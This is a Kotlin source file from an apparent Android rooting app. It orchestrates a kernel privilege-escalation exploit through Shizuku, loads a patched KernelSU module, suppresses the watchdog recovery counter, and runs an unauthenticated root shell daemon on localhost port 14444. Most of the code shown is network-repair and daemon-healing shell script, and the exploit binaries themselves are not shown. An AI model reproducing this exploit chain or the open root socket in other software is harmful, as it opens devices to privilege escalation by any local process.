package com.sunday.hanroot

import android.content.Context
import android.util.Base64
import android.util.Log
import rikka.shizuku.Shizuku
import java.io.BufferedReader
import java.io.File
import java.io.InputStreamReader
import java.nio.ByteBuffer
import java.nio.ByteOrder
import kotlin.concurrent.thread

/**
 * RootEngine — 通过 Shizuku (adb shell, uid 2000) 执行 native 工具，完成整套提权+加载流程。
 *
 * 关键事实（来自本项目实测）：
 *  - 提权 exploit 必须在 adb shell / Shizuku 的 uid 2000 上下文运行：
 *    App 沙箱内 io_uring_setup 被 seccomp 拦截，且读不到 /proc/slabinfo。
 *  - ko 的加载/符号重定位都在拿到 root 之后进行。
 *  - 流程：等待负载回落 -> pwn_stage 提权 -> dump kallsyms -> ko_patch -> insmod -> 授权。
 */
object RootEngine {

    private const val TAG = "RootEngine"
    private const val DEV = "/data/local/tmp"

    /**
     * 日志汇聚：由 MainActivity 注入 appendLog，把所有底层命令执行细节写进日志页，
     * 方便测试新功能时一键抓取完整信息。为 null 时不记录。
     */
    var logSink: ((String) -> Unit)? = null
    private fun logExec(cmd: String, r: ExecResult, channel: String = "shizuku") {
        if (logSink == null) return
        val out = (r.stdout + if (r.stderr.isNotBlank()) "\n[stderr] " + r.stderr else "").trim()
        val clipped = if (out.length > 800) out.take(800) + " …(已截断 ${out.length} 字符)" else out
        runCatching {
            logSink?.invoke("CMD[$channel] exit=${r.exitCode} $cmd" +
                if (clipped.isNotEmpty()) "  → $clipped" else "")
        }
    }

    // assets/bin 下的二进制会被 releaseAssets() 放到 /data/local/tmp 并 chmod 755
    private const val PWN = "$DEV/pwn_stage"
    private const val PWN_180 = "$DEV/pwn_stage_180"
    private const val VERMAGIC_194 = "5.15.194-android13-8-gd1cdcc28f0f7 SMP preempt mod_unload modversions aarch64"
    private const val VERMAGIC_180 = "5.15.180-android13-8-g1c54d617912d SMP preempt mod_unload modversions aarch64"
    private const val PAYLOAD = "$DEV/root_payload"
    private const val KO_PATCH = "$DEV/ko_patch"
    private const val KSU_KO = "$DEV/ksu-magic5-35257-uapi6.ko"
    // AMM-AN00 (gef70c8ac1ab0, 5.15.194) 用单独编译的 ksu-amm-gef70c8a.ko：
    // 标准 GKI 布局 tasks=0x4d0 / cred=0x798；内置 ksu-magic5 是 gd1cdcc/5.15.180 ABI (cred=0x750)，
    // 在 AMM 上加载会在 setup_ksu_cred 触发内核 Oops、停在 Loading。
    private const val KSU_FINAL = "$DEV/ksu_final.ko"
    private const val KS = "$DEV/ks_live.txt"
    /** 独立 root 客户端：走 143204 的 14444 root 通道，不依赖 KernelSU 授权 / Shizuku */
    private const val HAN_SU = "$DEV/han_su"
    /** rescue-party-observer 的异常启动计数；软重启前删掉可避免软重启被抬成完整重启。 */
    private const val WATCHDOG_MITIGATION = "/metadata/watchdog/mitigation_count.txt"
    /** 删除失败时使用固定文案，UI 据此弹出 Root 授权引导。 */
    const val WATCHDOG_NEED_ROOT = "看门狗计数删除失败：请先在管理器给 HAN Root 授权 Root"

    /** 保存 Application Context，供 Shizuku binder 重绑使用 */
    @Volatile
    private var appCtx: Context? = null
    fun init(ctx: Context) { appCtx = ctx.applicationContext }
    @Volatile
    private var shizukuRebindUntil = 0L

    /**
     * 设备是否满足 Shizuku 执行条件。
     * 【2026-12-27】软重启/完整重启后 Shizuku 服务会换新 binder，而 App 进程可能缓存旧 binder，
     * 此时 Shizuku.pingBinder() 为 false（截图里的 SHIZUKU_DOWN）。这里先向 Shizuku 管理器的
     * Provider 重新取一次 binder（requestBinderForNonProviderProcess），再复检，避免要求用户手动重启 Shizuku。
     */
    fun shizukuAvailable(): Boolean = try {
        if (!Shizuku.pingBinder()) {
            val now = System.currentTimeMillis()
            if (now >= shizukuRebindUntil) {
                shizukuRebindUntil = now + 5_000
                appCtx?.let { ctx ->
                    runCatching { rikka.shizuku.ShizukuProvider.requestBinderForNonProviderProcess(ctx) }
                }
            }
        }
        Shizuku.pingBinder() && Shizuku.checkSelfPermission() == android.content.pm.PackageManager.PERMISSION_GRANTED
    } catch (e: Throwable) {
        Log.w(TAG, "shizuku not available", e)
        false
    }

    /**
     * 本次开机的唯一标识。完整重启会变化，软重启（userspace reboot）保持不变。
     * 用它判断 root/LSPosed 完成态是否仍属于同一次开机，避免仅靠 uptime/elapsedRealtime
     * 在完整重启后再次满足阈值而误报“已 Root”。
     */
    fun bootId(): String? = runCatching {
        File("/proc/sys/kernel/random/boot_id").readText().trim().ifEmpty { null }
    }.getOrDefault(null)

    /** 检查当前是否已取得 root；优先 14444 root shell，其次 Shizuku，最后 App 直接 su */
    fun isRooted(): Boolean {
        val viaSocket = runCatching {
            execRootSocket("id", 5_000).stdout.contains("uid=0(root)")
        }.getOrDefault(false)
        if (viaSocket) return true
        val viaShizuku = runCatching {
            val r = exec("su -c id", timeoutMs = 8_000)
            r.exitCode == 0 && (r.stdout + r.stderr).contains("uid=0(root)")
        }.getOrDefault(false)
        if (viaShizuku) return true
        return runCatching {
            val r = execLocalRoot("id", 12_000)
            r.exitCode == 0 && (r.stdout + r.stderr).contains("uid=0(root)")
        }.getOrDefault(false)
    }

    /**
     * 关机 / 重启。
     * 【坑】旧实现只用 Shizuku 的 uid 2000 shell 执行 `reboot`，部分机型 shell 没有
     * CAP_SYS_BOOT 或 setprop sys.powerctl 被 SELinux 拒绝，命令失败但 Result 被吞掉，
     * 用户看到的就是「点确认没反应」。现在优先走 root(su)，逐级回退到普通 shell。
     * 命令一旦生效设备立刻重启/关机、进程会被断开，因此「无明确权限错误」即视为已下发。
     */
    fun powerOff(): Result<Unit> = runCatching { issuePower("-p", "shutdown") }

    /** 完整重启，会丢失临时 Root */
    fun restart(): Result<Unit> = runCatching { issuePower("", "reboot") }

    /**
     * 手动「修复网络」（功能页按钮）：通用版软重启后网络恢复。
     * 与早期内置自动恢复不同：
     *  - 动态识别 WiFi 接口（wlan* / swlan*），不写死 wlan0；
     *  - 网关多来源：缓存 / 路由表 / dhcp 属性 / dumpsys connectivity / 网段推断；
     *  - 遍历 ip rule 中该接口涉及的全部 lookup 表（含数字表），逐个检查并补默认路由；
     *  - 先跑常规流程：有 IPv4 才检查/补默认路由（直接补路由，4×2s 重试并记录真实
     *    rc/errno），MULTICAST 标志缺失时先尝试 ip link set multicast on；
     *  - 局域网组播只做只读诊断与轻量补 MULTICAST 标志，绝不因此重启 netd 或重连 WiFi；
     *  - 若常规流程后仍无 IPv4 / 无 WiFi 接口 / 最终 IP 不通，最后才统一用重启 netd
     *    兜底（与 1.0.8-dev 一致，不额外重连 WiFi、不重启 WiFi 驱动），等收敛后
     *    如实回报最终连通性与局域网状态。
     * 需 root（execSu 走 14444 / su）。
     */
    fun fixNetwork(): Result<String> = runCatching {
        // 【2026-12-31 MAA-AN10 实测】定向 zygote 重启后 14444 守护/Shizuku 可能都掉线：
        // 先像软重启/修复 LSP 一样探活 su 通道，失败就先重建 14444 再继续；
        // 仍不可用则明确报 Root 通道错误，避免长脚本白等 45s 后只弹笼统「修复失败」。
        var probe = runCatching { execSu("id", 8_000) }.getOrNull()
        var probeText = probe?.let { it.stdout + it.stderr }.orEmpty()
        if (probe == null || !probeText.contains("uid=0")) {
            runCatching { ensureKsuContextDaemon() }
            probe = runCatching { execSu("id", 8_000) }.getOrNull()
            probeText = probe?.let { it.stdout + it.stderr }.orEmpty()
        }
        if (probe == null || !probeText.contains("uid=0")) {
            throw IllegalStateException(
                "ROOT_CHANNEL_UNAVAILABLE:Root 通道不可用（14444 守护、Shizuku、本地 su 均不可用），请重新一键 Root"
            )
        }
        val cmd = """


IFACE=""
for d in /sys/class/net/wlan* /sys/class/net/swlan*; do
  [ -d "${'$'}d" ] || continue
  n=${'$'}{d##*/}
  if ip -4 addr show "${'$'}n" 2>/dev/null | grep -q 'inet '; then IFACE="${'$'}n"; break; fi
  [ -z "${'$'}IFACE" ] && IFACE="${'$'}n"
done
echo "IFACE=${'$'}{IFACE:-none}"
# 默认网络 / 蜂窝状态探测
get_defnet() {
  # dumpsys connectivity 在负载高时单次可达 1~2s，只跑一次并落盘解析，避免拖过 han_su 超时
  dumpsys connectivity > /data/local/tmp/han_dc.txt 2>/dev/null
  DEFNET_ID=${'$'}(sed -n 's/.*Active default network: \([0-9]*\).*/\1/p' /data/local/tmp/han_dc.txt | head -1)
  DEFNET=none
  if [ -n "${'$'}DEFNET_ID" ]; then
    case "${'$'}(grep -m1 "NetworkAgentInfo{network{${'$'}DEFNET_ID}" /data/local/tmp/han_dc.txt)" in
      *WIFI*) DEFNET=wifi ;;
      *CELLULAR*) DEFNET=cellular ;;
      *) DEFNET=other ;;
    esac
  fi
}
mobile_up() { ip -4 addr show 2>/dev/null | grep -qE 'inet .* (rmnet|ccmni)' && echo ok || echo none; }
mobile_recover() {
  # 【2026-12-31 MAA-AN10 实测】定向 zygote 重启后 phone binder 可能已死：
  # `svc data` 会报 Failure calling service phone 且可能阻塞十几秒，必须加 timeout，
  # 否则整个脚本拖过 han_su 45s 超时被截断成 no response；检测到 phone 死了就跳过。
  echo "MOBILE_RECOVER_START"
  OUT=${'$'}(timeout 5 svc data disable 2>&1)
  echo "${'$'}OUT"
  case "${'$'}OUT" in
    *"Failure calling service phone"*|*"Can't find service: phone"*)
      echo "PHONE_SERVICE_UNAVAILABLE"
      return 0 ;;
  esac
  sleep 2
  timeout 5 svc data enable 2>&1
  sleep 4
  echo "MOBILE_RECOVER_DONE"
}
mobile_recover_fast() {
  # 重启 netd 后再补切一次数据开关，让 Telephony 重新发起数据呼叫并注册默认网络。
  # 【2026-12-31 MAA-AN10 反馈】定向 zygote 重启后 phone 进程需要几十秒才恢复，
  # 期间 `svc data` 报 Failure calling service phone；切一次默认数据卡（卡1/卡2）
  # 即可让 Telephony 重新选卡拨号。这里在 phone 暂不可用时等几秒重试一次。
  echo "MOBILE_RECOVER2_START"
  t=0
  while [ ${'$'}t -lt 2 ]; do
    OUT=${'$'}(timeout 3 svc data disable 2>&1)
    echo "${'$'}OUT"
    case "${'$'}OUT" in
      *"Failure calling service phone"*|*"Can't find service: phone"*)
        echo "PHONE_SERVICE_UNAVAILABLE try=${'$'}t"
        sleep 3
        t=${'$'}((t+1))
        continue ;;
    esac
    sleep 1
    timeout 3 svc data enable 2>&1
    sleep 3
    echo "MOBILE_RECOVER2_DONE"
    return 0
  done
  echo "PHONE_SERVICE_UNAVAILABLE_FINAL"
}
defping() {
  PING_IP=${'$'}(ping -c 1 -W 1 223.5.5.5 >/dev/null 2>&1 && echo OK || echo FAIL)
  PING_DNS=${'$'}(ping -c 1 -W 1 www.baidu.com >/dev/null 2>&1 && echo OK || echo FAIL)
}
NETD_SAFE_RESTART() {
  # 【2027-01-02 LGE-AN00 硬重启纠错】定向 zygote 重启的后台自愈脚本仍在收敛时，
  # 同时 ctl.restart netd 会让 netd/system_server 竞态触发 Honor 硬重启。
  # 这里做互斥 + 防抖 + 后台脱离执行；netd 启停仍只由手动「修复网络」发起。
  HEAL_PID=""
  if [ -r /data/local/tmp/han_heal_active.pid ]; then
    HP=${'$'}(cat /data/local/tmp/han_heal_active.pid 2>/dev/null | tr -d ' \r\n')
    case "${'$'}HP" in ''|*[!0-9]*) ;; *) [ -d "/proc/${'$'}HP" ] && HEAL_PID="${'$'}HP" ;; esac
  fi
  if [ -z "${'$'}HEAL_PID" ]; then
    for p in /proc/[0-9]*; do
      pid=${'$'}{p##*/}
      [ "${'$'}pid" = "${'$'}$" ] || [ "${'$'}pid" = "${'$'}PPID" ] && continue
      ARGS=${'$'}(tr '\0' ' ' < "${'$'}p/cmdline" 2>/dev/null) || continue
      case "${'$'}ARGS" in
        *han_post_zygote_heal.sh*|*han_zn_activate.sh*) HEAL_PID="${'$'}pid"; break ;;
      esac
    done
  fi
  if [ -n "${'$'}HEAL_PID" ]; then
    echo "NETD_RESTART_SKIPPED_HEAL_ACTIVE pid=${'$'}HEAL_PID（后台自愈收敛中，请稍后再点修复网络）"
    return 1
  fi
  [ "${'$'}(getprop sys.boot_completed 2>/dev/null)" = "1" ] || {
    echo "NETD_RESTART_SKIPPED_BOOT_INCOMPLETE"
    return 1
  }
  NOW=${'$'}(date +%s)
  LAST=${'$'}(cat /data/local/tmp/han_netd_restart.lock 2>/dev/null | tr -d ' \r\n')
  if [ -n "${'$'}LAST" ] && [ $((NOW - LAST)) -lt 120 ]; then
    echo "NETD_RESTART_SKIPPED_DEBOUNCE"
    return 1
  fi
  echo "${'$'}NOW" > /data/local/tmp/han_netd_restart.lock
  STATE=${'$'}(getprop init.svc.netd 2>/dev/null)
  if [ "${'$'}STATE" = "running" ]; then
    (setsid sh -c 'sleep 1; setprop ctl.restart netd' >/dev/null 2>&1 &)
    echo "NETD_RESTART_SCHEDULED state=${'$'}STATE"
  else
    (setsid sh -c 'sleep 1; setprop ctl.start netd' >/dev/null 2>&1 &)
    echo "NETD_START_SCHEDULED state=${'$'}{STATE:-none}"
  fi
  return 0
}
get_defnet
MOBILE_UP=${'$'}(mobile_up)
echo "DEFNET=${'$'}DEFNET"
echo "MOBILE_UP=${'$'}MOBILE_UP"
if [ -z "${'$'}IFACE" ]; then
  echo "NO_WIFI_IFACE（未找到 WiFi 接口，尝试流量恢复）"
  if [ "${'$'}DEFNET" = "none" ]; then
    mobile_recover
    get_defnet
    echo "DEFNET_AFTER=${'$'}DEFNET"
  fi
  if [ "${'$'}DEFNET" = "none" ]; then
    NETD_SAFE_RESTART
    sleep 3
    get_defnet
    echo "DEFNET_AFTER=${'$'}DEFNET"
  fi
  if [ "${'$'}DEFNET" = "none" ]; then
    mobile_recover_fast
    get_defnet
    echo "DEFNET_AFTER=${'$'}DEFNET"
  fi
  defping
  echo "LAN_STATUS=na"
  echo "PING_IP=${'$'}PING_IP"
  echo "PING_DNS=${'$'}PING_DNS"
  exit 0
fi
# 局域网组播/广播通路检查：定向 zygote 重启后 netd 规则或 wlan0 组播状态
# 可能不同步，表现为外网正常但发现不了局域网设备、QQ 图片发不出（微信走服务器中转正常）。
LAN_MCAST=unknown
LAN_SUBNET_ROUTE=unknown
LAN_DROP_RULE=0
lan_check() {
  LAN_MCAST=${'$'}(ip link show dev "${'$'}IFACE" 2>/dev/null | grep -qi MULTICAST && echo on || echo off)
  # 网段路由可能只存在于策略路由表（table wlan0 / 10xx），必须查 table all
  LAN_SUBNET_ROUTE=${'$'}(ip -4 route show table all dev "${'$'}IFACE" 2>/dev/null | grep -qE '^[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+/[0-9]+ ' && echo ok || echo missing)
  # 【2026-12-31 MAG-AN00 实测】只统计会作用于 wlan0 的 DROP/REJECT：
  # 排除蜂窝/虚拟出口（高通 nm_qti_filter_ssdp_dropper 对 rmnet_data+ 丢 SSDP 1900
  # 的规则与 wlan0 无关，曾导致每次误报 LAN_STATUS=bad）；255. 收紧为广播地址。
  LAN_DROP_RULE=${'$'}(iptables -S 2>/dev/null | grep -iE 'DROP|REJECT' | grep -ivE -- '-o [^ ]*(rmnet|dummy|ccmni)' | grep -icE '224\.|239\.|255\.255\.255\.255|5353|1900')
  [ -n "${'$'}LAN_DROP_RULE" ] || LAN_DROP_RULE=0
}
lan_check
echo "LAN_MCAST=${'$'}LAN_MCAST"
echo "LAN_SUBNET_ROUTE=${'$'}LAN_SUBNET_ROUTE"
echo "LAN_DROP_RULE=${'$'}LAN_DROP_RULE"
IPADDR=${'$'}(ip -4 addr show "${'$'}IFACE" 2>/dev/null | sed -n 's/.*inet \([0-9.]*\).*/\1/p' | head -1)
echo "IP=${'$'}{IPADDR:-none}"
WIFI_PING_IP=FAIL
WIFI_PING_DNS=FAIL
if [ -n "${'$'}IPADDR" ]; then
# 网关必须与当前 IP 同网段，否则换 WiFi 后旧缓存会导致 "Nexthop has invalid gateway"
SUBNET=${'$'}(echo "${'$'}IPADDR" | cut -d. -f1-3)
GW=""
CAND=${'$'}(cat /data/local/tmp/han_wifi_gw 2>/dev/null | tr -d ' \r\n')
[ -n "${'$'}CAND" ] && [ "${'$'}(echo "${'$'}CAND" | cut -d. -f1-3)" = "${'$'}SUBNET" ] && GW="${'$'}CAND"
if [ -z "${'$'}GW" ]; then
  CAND=${'$'}(ip -4 route show table all 2>/dev/null | grep -m1 "default via .* dev ${'$'}IFACE" | sed -n 's/.*default via \([0-9.]*\).*/\1/p')
  [ -n "${'$'}CAND" ] && [ "${'$'}(echo "${'$'}CAND" | cut -d. -f1-3)" = "${'$'}SUBNET" ] && GW="${'$'}CAND"
fi
if [ -z "${'$'}GW" ]; then
  CAND=${'$'}(getprop dhcp.${'$'}IFACE.gateway 2>/dev/null)
  [ -n "${'$'}CAND" ] && [ "${'$'}(echo "${'$'}CAND" | cut -d. -f1-3)" = "${'$'}SUBNET" ] && GW="${'$'}CAND"
fi
[ -z "${'$'}GW" ] && GW="${'$'}SUBNET.1"
echo "GW=${'$'}GW"
echo "ACTIVE_NET=${'$'}{DEFNET_ID:-none}"
echo "DNS=${'$'}(getprop net.dns1 2>/dev/null)/${'$'}(getprop net.dns2 2>/dev/null)"
TABLES=${'$'}(ip rule 2>/dev/null | grep "oif ${'$'}IFACE" | grep -o 'lookup [^ ]*' | awk '{print ${'$'}2}' | sort -u)
[ -z "${'$'}TABLES" ] && TABLES=${'$'}(ip rule 2>/dev/null | grep "${'$'}IFACE" | grep -o 'lookup [^ ]*' | awk '{print ${'$'}2}' | sort -u)
[ -z "${'$'}TABLES" ] && TABLES="${'$'}IFACE"
echo "TABLES=${'$'}(echo ${'$'}TABLES)"
HAS_DEFAULT=0
for t in ${'$'}TABLES main; do
  if ip -4 route show table "${'$'}t" 2>/dev/null | grep -q '^default '; then HAS_DEFAULT=1; break; fi
done
if [ "${'$'}HAS_DEFAULT" = "1" ]; then
  echo "ROUTE_ALREADY_OK"
else
  for try in 1 2 3 4; do
    sleep 2
    HAS_DEFAULT=0
    for t in ${'$'}TABLES main; do
      if ip -4 route show table "${'$'}t" 2>/dev/null | grep -q '^default '; then HAS_DEFAULT=1; break; fi
    done
    if [ "${'$'}HAS_DEFAULT" = "1" ]; then echo "ROUTE_OK try=${'$'}try"; break; fi
    for t in ${'$'}TABLES main; do
      ip -4 route replace default via "${'$'}GW" dev "${'$'}IFACE" table "${'$'}t" 2>/tmp/han_net_err
      rc=${'$'}?
      echo "ROUTE_RESTORE try=${'$'}try table=${'$'}t rc=${'$'}rc err=${'$'}(cat /tmp/han_net_err 2>/dev/null)"
    done
  done
fi
WIFI_PING_IP=${'$'}(ping -I ${'$'}IFACE -c 1 -W 1 223.5.5.5 >/dev/null 2>&1 && echo OK || echo FAIL)
WIFI_PING_DNS=${'$'}(ping -I ${'$'}IFACE -c 1 -W 1 www.baidu.com >/dev/null 2>&1 && echo OK || echo FAIL)
else
  echo "WIFI_NO_IP（WiFi 未获取到 IPv4，跳过前置路由修复）"
fi
# 常规轻量恢复：仅补 MULTICAST 标志，不重启 netd、不重连 WiFi
if [ "${'$'}LAN_MCAST" != "on" ]; then
  ip link set dev "${'$'}IFACE" multicast on 2>/dev/null
  echo "MULTICAST_ON"
  lan_check
fi
# 1) 默认网络缺失：切一次移动数据开关（不要求 rmnet 已有 IP——定向 zygote 重启后
#    数据呼叫可能根本没建立，此时也要靠开关重新拨号，不能因为 MOBILE_UP=none 跳过）
if [ "${'$'}DEFNET" = "none" ]; then
  mobile_recover
  get_defnet
  echo "DEFNET_AFTER=${'$'}DEFNET"
fi
# 2) WiFi 无 IPv4 / WiFi 外网不通 / 数据面通了但系统仍无默认网络（DEFNET=none），
#    且默认网络不是可用蜂窝：netd 兜底（不重连 WiFi）。定向 zygote 重启后
#    system_server/ConnectivityService 重建但 netd 保留旧状态，会出现路由补好后
#    仍 Active default network: none，必须重启 netd 让系统重新注册网络。
if { [ -z "${'$'}IPADDR" ] || [ "${'$'}WIFI_PING_IP" != "OK" ] || [ "${'$'}DEFNET" = "none" ]; } && [ "${'$'}DEFNET" != "cellular" ]; then
  echo "NETD_FALLBACK_START"
  ip link set dev "${'$'}IFACE" multicast on 2>/dev/null
  NETD_SAFE_RESTART
  sleep 3
  for t in 1 2 3 4 5 6; do
    IPADDR=${'$'}(ip -4 addr show "${'$'}IFACE" 2>/dev/null | sed -n 's/.*inet \([0-9.]*\).*/\1/p' | head -1)
    [ -n "${'$'}IPADDR" ] && break
    sleep 1
  done
  echo "AFTER_IP=${'$'}{IPADDR:-none}"
  ROUTE_AFTER=${'$'}(ip -4 route show table all 2>/dev/null | grep -m1 "default .* dev ${'$'}IFACE")
  echo "AFTER_ROUTE=${'$'}{ROUTE_AFTER:-missing}"
  lan_check
  echo "AFTER_LAN_MCAST=${'$'}LAN_MCAST"
  echo "AFTER_LAN_SUBNET_ROUTE=${'$'}LAN_SUBNET_ROUTE"
  echo "AFTER_LAN_DROP_RULE=${'$'}LAN_DROP_RULE"
  WIFI_PING_IP=${'$'}(ping -I ${'$'}IFACE -c 1 -W 1 223.5.5.5 >/dev/null 2>&1 && echo OK || echo FAIL)
  WIFI_PING_DNS=${'$'}(ping -I ${'$'}IFACE -c 1 -W 1 www.baidu.com >/dev/null 2>&1 && echo OK || echo FAIL)
  echo "NETD_FALLBACK_DONE"
  get_defnet
  echo "DEFNET_AFTER=${'$'}DEFNET"
  if [ "${'$'}DEFNET" = "none" ]; then
    mobile_recover_fast
    get_defnet
    echo "DEFNET_AFTER=${'$'}DEFNET"
  fi
fi
# 3) 最终以默认路由外网连通性为准
defping
LAN_BAD=0
if [ "${'$'}LAN_MCAST" != "on" ] || [ "${'$'}LAN_SUBNET_ROUTE" != "ok" ] || [ "${'$'}LAN_DROP_RULE" -gt 0 ]; then LAN_BAD=1; fi
if [ -n "${'$'}IPADDR" ]; then
  echo "LAN_STATUS=${'$'}([ "${'$'}LAN_BAD" = "0" ] && echo ok || echo bad)"
else
  echo "LAN_STATUS=na"
fi
echo "DEFNET=${'$'}DEFNET"
echo "MOBILE_UP=${'$'}(mobile_up)"
echo "PING_IP=${'$'}PING_IP"
echo "PING_DNS=${'$'}PING_DNS"
""".trimIndent()
        // 统一走 execSu 三级回退（内置 14444 → Shizuku su → 本地 /system/bin/su），
        // 内置 su 不可用时自动回退；首轮全失败时借可用 su 通道重建 14444 后再试一次。
        var r = runCatching { execSu(cmd, 60_000) }.getOrNull()
        // 若首轮已经走到 netd 兜底（日志里出现 NETD_FALLBACK_START / *_SCHEDULED），
        // 即使 14444 因 netd 波动断连，也绝不整脚本重跑第二次，避免双重 netd 启停叠加硬重启。
        val firstOut = (r?.stdout.orEmpty() + "\n" + r?.stderr.orEmpty()).trim()
        val touchedNetd = firstOut.contains("NETD_FALLBACK_START") ||
            firstOut.contains("NETD_RESTART_SCHEDULED") || firstOut.contains("NETD_START_SCHEDULED")
        if ((r == null || execDenied(r)) && !touchedNetd) {
            runCatching { ensureKsuContextDaemon() }
            r = runCatching { execSu(cmd, 60_000) }.getOrNull()
        }
        val out = (r?.stdout.orEmpty() + "\n" + r?.stderr.orEmpty()).trim()
        if (r == null || r.exitCode != 0) {
            throw IllegalStateException(out.ifBlank { "修复网络失败 (exit=${r?.exitCode})" })
        }
        out
    }

    /** 功能页网络卡片状态：WiFi、默认网络/移动数据与默认路由连通性 */
    data class NetStatus(
        val available: Boolean = false,
        val iface: String = "",
        val ip: String = "",
        val gw: String = "",
        val routeOk: Boolean = false,
        val pingIp: Boolean = false,
        val pingDns: Boolean = false,
        val defaultNet: String = "none",
        val mobileUp: Boolean = false,
        val defaultPing: Boolean = false,
        val defaultDns: Boolean = false
    ) {
        /** 默认网络存在且外网+DNS 正常：网络卡片正常、修复网络按钮置灰 */
        val healthy: Boolean
            get() = available && defaultNet != "none" && defaultNet.isNotEmpty() && defaultDns
    }

    /** 读取当前网络状态（需 root 或 Shizuku/shell；只读探测，不做任何修改） */
    fun netStatus(): NetStatus {
        val cmd = """

IFACE=""
for d in /sys/class/net/wlan* /sys/class/net/swlan*; do
  [ -d "${'$'}d" ] || continue
  n=${'$'}{d##*/}
  if ip -4 addr show "${'$'}n" 2>/dev/null | grep -q 'inet '; then IFACE="${'$'}n"; break; fi
  [ -z "${'$'}IFACE" ] && IFACE="${'$'}n"
done
echo "IFACE=${'$'}{IFACE:-none}"
if [ -n "${'$'}IFACE" ]; then
  IP=${'$'}(ip -4 addr show "${'$'}IFACE" 2>/dev/null | sed -n 's/.*inet \([0-9.]*\).*/\1/p' | head -1)
  echo "IP=${'$'}{IP:-none}"
  GW=${'$'}(cat /data/local/tmp/han_wifi_gw 2>/dev/null | tr -d ' \r\n')
  [ -z "${'$'}GW" ] && GW=${'$'}(ip -4 route show table all 2>/dev/null | grep -m1 "default .* dev ${'$'}IFACE" | sed -n 's/.*default via \([0-9.]*\).*/\1/p')
  echo "GW=${'$'}{GW:-none}"
  if ip -4 route show table all 2>/dev/null | grep -q "default .* dev ${'$'}IFACE"; then echo ROUTE=ok; else echo ROUTE=missing; fi
  echo "PING_IP=${'$'}(ping -I ${'$'}IFACE -c 1 -W 1 223.5.5.5 >/dev/null 2>&1 && echo OK || echo FAIL)"
  echo "PING_DNS=${'$'}(ping -I ${'$'}IFACE -c 1 -W 1 www.baidu.com >/dev/null 2>&1 && echo OK || echo FAIL)"
else
  echo "IP=none"
  echo "GW=none"
  echo ROUTE=missing
  echo PING_IP=FAIL
  echo PING_DNS=FAIL
fi
dumpsys connectivity > /data/local/tmp/han_dc.txt 2>/dev/null
DEFNET_ID=${'$'}(sed -n 's/.*Active default network: \([0-9]*\).*/\1/p' /data/local/tmp/han_dc.txt | head -1)
DEFNET=none
if [ -n "${'$'}DEFNET_ID" ]; then
  case "${'$'}(grep -m1 "NetworkAgentInfo{network{${'$'}DEFNET_ID}" /data/local/tmp/han_dc.txt)" in
    *WIFI*) DEFNET=wifi ;;
    *CELLULAR*) DEFNET=cellular ;;
    *) DEFNET=other ;;
  esac
fi
echo "DEFNET=${'$'}DEFNET"
echo "MOBILE_UP=${'$'}(ip -4 addr show 2>/dev/null | grep -qE 'inet .* (rmnet|ccmni)' && echo ok || echo none)"
echo "DEF_PING_IP=${'$'}(ping -c 1 -W 1 223.5.5.5 >/dev/null 2>&1 && echo OK || echo FAIL)"
echo "DEF_PING_DNS=${'$'}(ping -c 1 -W 1 www.baidu.com >/dev/null 2>&1 && echo OK || echo FAIL)"
""".trimIndent()
        val rootOut = runCatching { execSu(cmd, 20_000) }.getOrNull()
            ?.let { (it.stdout + "\n" + it.stderr) }.orEmpty()
        // 只读网络探测优先走 Shizuku / 普通 shell（ip / ping 无需 root），
        // 不可用时再回退 root 通道；都读不到才由 UI 提示需要临时 Root。
        val shellOut = runCatching { exec(cmd, 20_000, log = false) }.getOrNull()
            ?.takeIf { it.exitCode == 0 && it.stdout.contains("IFACE=") }
            ?.let { (it.stdout + "\n" + it.stderr) }.orEmpty()
        val finalOut = if (shellOut.isNotEmpty()) shellOut else rootOut
        fun v(k: String): String = finalOut.lineSequence().map { it.trim() }
            .firstOrNull { it.startsWith("$k=") }?.substringAfter("=")?.trim().orEmpty()
        return NetStatus(
            available = finalOut.contains("IFACE="),
            iface = v("IFACE").let { if (it == "none") "" else it },
            ip = v("IP").let { if (it == "none") "" else it },
            gw = v("GW").let { if (it == "none") "" else it },
            routeOk = v("ROUTE") == "ok",
            pingIp = v("PING_IP") == "OK",
            pingDns = v("PING_DNS") == "OK",
            defaultNet = v("DEFNET").ifEmpty { "none" },
            mobileUp = v("MOBILE_UP") == "ok",
            defaultPing = v("DEF_PING_IP") == "OK",
            defaultDns = v("DEF_PING_DNS") == "OK"
        )
    }

    /**
     * 14444 守护自愈公共 shell 函数（watchdog 与 KSU service.d 共用）。
     * 【2026-12-31 MAG-AN00 实证根治】旧 root_payload 监听 socket 无 CLOEXEC、fork 的 sh
     * 也不 close(l)，导致 ZN 的 zn-nsdaemon-zygote 等后代继承 fd 3 持有 14444；kill -9
     * 父进程后端口不释放，新守护 bind 失败只 sleep，han_su 连进无主监听口 → 超时。
     * 新二进制已在子进程 close(l)+SOCK_CLOEXEC 根治；脚本侧仍保留兜底：
     * 探活一律 timeout 3；先 TERM 后 KILL；端口未释放时不再盲目拉起（记 DAEMON_PORT_LEAK）；
     * 重建后必须实测 han_su id 返回 uid=0(root)；netd 启停完全不自动干预（仅手动修复网络）。
     */
    private val DAEMON_HEAL_FUNCS: String = """#!/system/bin/sh
LOG=/data/local/tmp/han_post_sr_watchdog.log
KILL_PAYLOAD() {
  for p in /proc/[0-9]*; do
    pid=${'$'}{p##*/}
    IFS= read -r -d '' a0 < "${'$'}p/cmdline" 2>/dev/null || continue
    case "${'$'}a0" in
      */root_payload|root_payload) kill -TERM "${'$'}pid" 2>/dev/null ;;
    esac
  done
  pk=0
  while [ ${'$'}pk -lt 15 ]; do
    grep -qi '0100007F:386C.* 0A ' /proc/net/tcp 2>/dev/null || break
    sleep 0.1
    pk=${'$'}((pk+1))
  done
  if grep -qi '0100007F:386C.* 0A ' /proc/net/tcp 2>/dev/null; then
    for p in /proc/[0-9]*; do
      pid=${'$'}{p##*/}
      IFS= read -r -d '' a0 < "${'$'}p/cmdline" 2>/dev/null || continue
      case "${'$'}a0" in
        */root_payload|root_payload) kill -9 "${'$'}pid" 2>/dev/null ;;
      esac
    done
    pk=0
    while [ ${'$'}pk -lt 20 ]; do
      grep -qi '0100007F:386C.* 0A ' /proc/net/tcp 2>/dev/null || break
      sleep 0.1
      pk=${'$'}((pk+1))
    done
  fi
}
PROBE_HAN_SU() {
  timeout 3 /data/local/tmp/han_su id 2>/dev/null | grep -q 'uid=0(root)'
}
LAUNCH_PAYLOAD() {
  if grep -qi '0100007F:386C.* 0A ' /proc/net/tcp 2>/dev/null; then
    echo "DAEMON_PORT_LEAK ${'$'}(date '+%H:%M:%S')" >> "${'$'}LOG"
    return 1
  fi
